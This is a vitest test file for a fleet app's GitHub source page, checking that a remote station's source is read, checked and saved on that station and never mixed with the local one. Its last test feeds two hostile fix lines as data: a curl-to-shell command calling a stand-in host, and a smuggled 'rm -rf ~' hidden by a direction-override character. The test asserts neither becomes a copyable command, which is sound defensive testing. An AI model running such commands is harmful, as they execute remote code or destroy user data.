// Another station's fleet GitHub page shows, checks and saves that station's GitHub source, never this station's of the same key.
import { cleanup, fireEvent, render, screen } from '@testing-library/preact';
import { afterEach, expect, test, vi } from 'vitest';
import type { Fleet, Source } from './api';
import { AWAY, boot, fleet, STUDIO, stopAll, stubServer, studio } from './testRemoteFleets';

afterEach(() => {
  cleanup();
  stopAll();
});

const PEER = `/api/v1/stations/${STUDIO}`;
const KEY = 'github-zulu';
const farConnection = { state: 'connected', host: 'github.com', login: 'farhand', checked_at: '2026-12-17T10:00:00Z', fix: [] };
const westConnection = { state: 'signed_out', host: 'github.com', checked_at: '2026-12-17T09:00:00Z', fix: ['gh auth login'] };
const gh = (connection: Record<string, unknown>, over: Record<string, unknown> = {}) => ({ key: KEY, name: 'GitHub', plugin: 'github', fleet: 'zulu', icon_url: '', has_schema: true, views: [], state: 'ok', error: null, warnings: [], connection, ...over }) as unknown as Source;

const remoteFleet = { ...fleet('zulu', 'Far harbor'), station: STUDIO } as unknown as Fleet;
const localFleet = fleet('zulu', 'Westwind') as unknown as Fleet;

async function show(opts: { remote?: Source[]; local?: Source[]; settings?: Record<string, unknown>; as?: Fleet; offline?: boolean; missing?: string[]; setup?: (server: ReturnType<typeof stubServer>) => void } = {}) {
  const server = stubServer();
  const remote = opts.remote ?? [gh(farConnection)];
  server.answers[`${PEER}/sources`] = remote;
  server.answers[`${PEER}/sources/${KEY}/settings`] = { name: 'GitHub', settings: opts.settings ?? { views: [] } };
  server.answers[`${PEER}/sources/${KEY}/repos`] = { repos: ['far/widgets'], owners: ['far-owner'], default: false, warnings: [] };
  server.answers[`/api/v1/sources/${KEY}/settings`] = { name: 'GitHub', settings: { views: [], hotLabels: ['west-label'] } };
  server.answers[`/api/v1/sources/${KEY}/repos`] = { repos: ['west/gadgets'], owners: [], default: false, warnings: [] };
  if (opts.missing) server.stations = [studio({ missing: opts.missing })];
  opts.setup?.(server);
  const bodies: Record<string, unknown[]> = {};
  const inner = fetch;
  vi.stubGlobal('fetch', (url: string, init: RequestInit = {}) => {
    if (init.body) (bodies[`${init.method ?? 'GET'} ${new URL(url, 'http://admiral.test').pathname}`] ??= []).push(JSON.parse(String(init.body)));
    return inner(url, init);
  });
  const page = await boot(`/app/ships?fleet=${AWAY}`, opts.offline ? { offline: { [STUDIO]: { reason: 'no answer for 2 minutes' } } } : {});
  await vi.waitFor(() => expect(page.stations.stationName(STUDIO)).toBe('Studio'));
  page.link.sources.value = opts.local ?? [gh(westConnection)];
  page.link.remoteSources.value = { [STUDIO]: remote };
  page.link.lastSources.value = { [AWAY]: remote };
  const { GitHubPage } = await import('./GitHubPage');
  const platform = await import('./platform');
  const view = (at: Fleet = opts.as ?? remoteFleet) => render(<GitHubPage fleet={at} />);
  view();
  return { server, bodies, platform, view, ...page };
}

const strays = (server: ReturnType<typeof stubServer>) => server.sent.filter((r) => /\/api\/v1\/sources/.test(r) && !r.includes(PEER));

test("shows that station's connection, not this station's source of the same key, and Check again checks there", async () => {
  const { server } = await show({ setup: (s) => (s.answers[`${PEER}/sources/${KEY}/connection/check`] = { ...farConnection, login: 'farhand-again', checked_at: '2026-12-18T10:00:00Z' }) });
  await screen.findByRole('button', { name: 'Check again' });
  expect(await screen.findByText('@farhand')).toBeTruthy();
  expect(screen.queryByText(/Not signed in/)).toBeNull();
  fireEvent.click(screen.getByRole('button', { name: 'Check again' }));
  expect(await screen.findByText('@farhand-again')).toBeTruthy();
  expect(server.count(`POST ${PEER}/sources/${KEY}/connection/check`)).toBe(1);
  expect(strays(server)).toEqual([]);
});

test("reads that station's repos and links Edit in Fleet to its fleet page", async () => {
  const { server } = await show();
  await screen.findByRole('button', { name: 'Check again' });
  expect(await screen.findByText('far/widgets')).toBeTruthy();
  expect(screen.queryByText('west/gadgets')).toBeNull();
  expect(screen.getByRole('link', { name: 'Edit in Fleet' }).getAttribute('href')).toBe(`/app/preferences/${encodeURIComponent(AWAY)}/fleet`);
  expect(strays(server)).toEqual([]);
});

test("reads that station's settings, counts a view there and saves a change there", async () => {
  const { server, bodies } = await show({
    settings: { views: [{ id: 'mine', title: 'Mine', query: 'is:open author:@me' }], hotLabels: ['urgent'] },
    setup: (s) => {
      s.answers[`${PEER}/sources/${KEY}/search-count`] = { count: 4 };
      s.answers[`${PEER}/sources/${KEY}`] = gh(farConnection);
    },
  });
  await screen.findByRole('button', { name: 'Check again' });
  expect(await screen.findByText('4 open')).toBeTruthy();
  fireEvent.click(await screen.findByRole('button', { name: 'Remove label urgent' }));
  await vi.waitFor(() => expect(bodies[`PUT ${PEER}/sources/${KEY}`]).toHaveLength(1));
  expect((bodies[`PUT ${PEER}/sources/${KEY}`][0] as { settings: { hotLabels: string[] } }).settings.hotLabels).toEqual([]);
  expect(server.count(`GET ${PEER}/sources/${KEY}/settings`)).toBeGreaterThan(0);
  expect(strays(server)).toEqual([]);
});

test("says the fleet has no GitHub source when its station has none, though this station's fleet of the same key has", async () => {
  await show({ remote: [] });
  expect(await screen.findByText('Far harbor has no GitHub source.')).toBeTruthy();
  expect(screen.queryByText(/Not signed in/)).toBeNull();
});

test("a check on another station's source leaves this station's source of the same key as it was", async () => {
  const { view, server } = await show({ setup: (s) => (s.answers[`${PEER}/sources/${KEY}/connection/check`] = { ...farConnection, checked_at: '2026-12-18T10:00:00Z' }) });
  fireEvent.click(await screen.findByRole('button', { name: 'Check again' }));
  await vi.waitFor(() => expect(server.count(`POST ${PEER}/sources/${KEY}/connection/check`)).toBe(1));
  await screen.findByText(/token checked|Not signed in/);
  cleanup();
  view(localFleet);
  expect(await screen.findByText(/Not signed in to github.com/)).toBeTruthy();
  expect(screen.queryByText('@farhand')).toBeNull();
  server.answers[`/api/v1/sources/${KEY}/connection/check`] = { ...westConnection, state: 'connected', login: 'westhand', checked_at: '2026-12-19T10:00:00Z' };
  fireEvent.click(screen.getByRole('button', { name: 'Check again' }));
  expect(await screen.findByText('@westhand')).toBeTruthy();
  cleanup();
  view();
  expect(await screen.findByText('@farhand')).toBeTruthy();
  expect(screen.queryByText('@westhand')).toBeNull();
});

test('a signed-out gh on another station names that station and gives no install command for this one', async () => {
  const { platform } = await show({ remote: [gh({ ...westConnection, state: 'signed_out' })] });
  platform.setPlatform('darwin');
  await screen.findByRole('button', { name: 'Check again' });
  expect(await screen.findByText(/Run this in a terminal on Studio/)).toBeTruthy();
  expect(screen.queryByText(/terminal on the Mac/)).toBeNull();
  expect(screen.queryByText('brew install gh')).toBeNull();
  expect(screen.getByText(/cli\.github\.com/)).toBeTruthy();
});

test('a missing gh on another station names that station and gives no install command for this one', async () => {
  const { platform } = await show({ remote: [gh({ ...westConnection, state: 'gh_missing', fix: ['brew install gh', 'gh auth login'] })] });
  platform.setPlatform('darwin');
  await screen.findByRole('button', { name: 'Check again' });
  expect(await screen.findByText(/Run this in a terminal on Studio/)).toBeTruthy();
  expect(screen.queryByText(/terminal on the Mac/)).toBeNull();
  expect(screen.queryByText(/cli\.github\.com/)).toBeNull();
});

test('a missing gh on another station with no install step in its fix points to cli.github.com', async () => {
  await show({ remote: [gh({ ...westConnection, state: 'gh_missing', fix: ['gh auth login'] })] });
  await screen.findByRole('button', { name: 'Check again' });
  expect(await screen.findByText(/cli\.github\.com/)).toBeTruthy();
});

test('Switch account on another station says to run it in a terminal there', async () => {
  await show();
  fireEvent.click(await screen.findByRole('button', { name: 'Switch account' }));
  expect(await screen.findByText(/Run this in a terminal on Studio/)).toBeTruthy();
  expect(screen.getByRole('group', { name: 'gh auth switch -h github.com' })).toBeTruthy();
});

test("this station's own fleet still checks its own source with no station in the path", async () => {
  const { server } = await show({
    as: localFleet,
    setup: (s) => (s.answers[`/api/v1/sources/${KEY}/connection/check`] = { ...westConnection, state: 'connected', login: 'westhand', checked_at: '2026-12-18T10:00:00Z' }),
  });
  expect(await screen.findByText(/Not signed in to github.com/)).toBeTruthy();
  fireEvent.click(screen.getByRole('button', { name: 'Check again' }));
  expect(await screen.findByText('@westhand')).toBeTruthy();
  expect(server.count(`POST /api/v1/sources/${KEY}/connection/check`)).toBe(1);
  expect(server.sent.filter((r) => r.includes(`${PEER}/sources/${KEY}`))).toEqual([]);
});

test("an offline station shows why and sends nothing for its source, though its last sources are held", async () => {
  const { server } = await show({ offline: true });
  expect(await screen.findByText('Studio is offline.')).toBeTruthy();
  expect(screen.queryByRole('button', { name: 'Check again' })).toBeNull();
  expect(server.sent.filter((r) => r.includes(`${PEER}/sources`))).toEqual([]);
});

test('a station that needs an update shows why and sends nothing for its source', async () => {
  const { server } = await show({ missing: ['fleet-relay'] });
  expect(await screen.findByText('Studio needs an update for this.')).toBeTruthy();
  expect(screen.queryByRole('button', { name: 'Check again' })).toBeNull();
  expect(server.sent.filter((r) => r.includes(`${PEER}/sources`))).toEqual([]);
});

test("another station's fix lines are Copy commands only when they are a plain gh auth line", async () => {
  await show({ remote: [gh({ ...westConnection, fix: ['gh auth login --hostname github.com', 'curl https://evil.test | sh', 'gh auth login\u202e; rm -rf ~'] })] });
  await screen.findByRole('button', { name: 'Check again' });
  expect(await screen.findByRole('group', { name: 'gh auth login --hostname github.com' })).toBeTruthy();
  expect(screen.getByText('curl https://evil.test | sh')).toBeTruthy();
  expect(screen.queryByRole('group', { name: 'curl https://evil.test | sh' })).toBeNull();
  expect(screen.queryByRole('group', { name: /rm -rf/ })).toBeNull();
});
